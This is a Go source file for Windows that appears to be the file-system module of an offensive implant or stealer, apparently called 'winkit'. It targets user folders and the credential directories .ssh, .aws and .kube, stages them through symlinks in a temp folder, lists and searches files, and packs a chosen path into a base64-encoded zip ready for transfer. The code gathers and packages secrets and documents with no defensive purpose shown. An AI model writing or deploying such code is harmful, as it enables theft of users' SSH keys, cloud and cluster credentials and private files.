//go:build windows

package fs

import (
	"archive/zip"
	"bytes"
	"encoding/base64"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"
	"time"
)

type HarvestEntry struct {
	Path    string
	Size    int64
	ModTime time.Time
}

func StandardTargets(userHome string) map[string]string {
	return map[string]string{
		"Desktop":   filepath.Join(userHome, "Desktop"),
		"Documents": filepath.Join(userHome, "Documents"),
		"Downloads": filepath.Join(userHome, "Downloads"),
		"Pictures":  filepath.Join(userHome, "Pictures"),
		"SSH":       filepath.Join(userHome, ".ssh"),
		"AWS":       filepath.Join(userHome, ".aws"),
		"Kube":      filepath.Join(userHome, ".kube"),
	}
}

func CreateStage(targets map[string]string) (string, error) {
	dir, err := os.MkdirTemp("", "winkit-stage-*")
	if err != nil {
		return "", err
	}
	for name, target := range targets {
		if _, err := os.Stat(target); err != nil {
			continue
		}
		_ = os.Symlink(target, filepath.Join(dir, name))
	}
	return dir, nil
}

func Harvest(stageDir string) ([]HarvestEntry, error) {
	var out []HarvestEntry
	entries, err := os.ReadDir(stageDir)
	if err != nil {
		return nil, err
	}
	for _, top := range entries {
		full := filepath.Join(stageDir, top.Name())
		resolved, err := filepath.EvalSymlinks(full)
		if err != nil {
			resolved = full
		}
		_ = filepath.WalkDir(resolved, func(p string, d os.DirEntry, err error) error {
			if err != nil || d.IsDir() {
				return nil
			}
			if len(out) >= 500 {
				return filepath.SkipAll
			}
			info, err := d.Info()
			if err != nil {
				return nil
			}
			out = append(out, HarvestEntry{
				Path:    p,
				Size:    info.Size(),
				ModTime: info.ModTime(),
			})
			return nil
		})
	}
	return out, nil
}

func FindFiles(root, pattern string, max int) ([]string, error) {
	if max <= 0 {
		max = 100
	}
	pat := strings.ToLower(pattern)
	var matches []string
	err := filepath.WalkDir(root, func(p string, d os.DirEntry, err error) error {
		if err != nil {
			return nil
		}
		if len(matches) >= max {
			return filepath.SkipAll
		}
		if strings.Contains(strings.ToLower(d.Name()), pat) {
			matches = append(matches, p)
		}
		return nil
	})
	return matches, err
}

func Tail(path string, lines int) (string, error) {
	if lines <= 0 {
		lines = 50
	}
	data, err := os.ReadFile(path)
	if err != nil {
		return "", err
	}
	all := strings.Split(strings.ReplaceAll(string(data), "\r\n", "\n"), "\n")
	if len(all) > lines {
		all = all[len(all)-lines:]
	}
	return strings.Join(all, "\n"), nil
}

func ZipToBase64(targetPath string, maxBytes int64) (string, int, error) {
	if maxBytes <= 0 {
		maxBytes = 10 * 1024 * 1024
	}
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	count := 0
	var total int64

	base := filepath.Dir(targetPath)
	err := filepath.Walk(targetPath, func(p string, info os.FileInfo, err error) error {
		if err != nil || info.IsDir() {
			return nil
		}
		if total+info.Size() > maxBytes {
			return fmt.Errorf("archive exceeds %d MB limit", maxBytes/(1024*1024))
		}
		rel, err := filepath.Rel(base, p)
		if err != nil {
			rel = filepath.Base(p)
		}
		w, err := zw.Create(filepath.ToSlash(rel))
		if err != nil {
			return err
		}
		f, err := os.Open(p)
		if err != nil {
			return nil
		}
		defer f.Close()
		n, err := io.Copy(w, f)
		if err != nil {
			return err
		}
		total += n
		count++
		return nil
	})
	if err != nil {
		zw.Close()
		return "", count, err
	}
	if err := zw.Close(); err != nil {
		return "", count, err
	}
	return base64.StdEncoding.EncodeToString(buf.Bytes()), count, nil
}
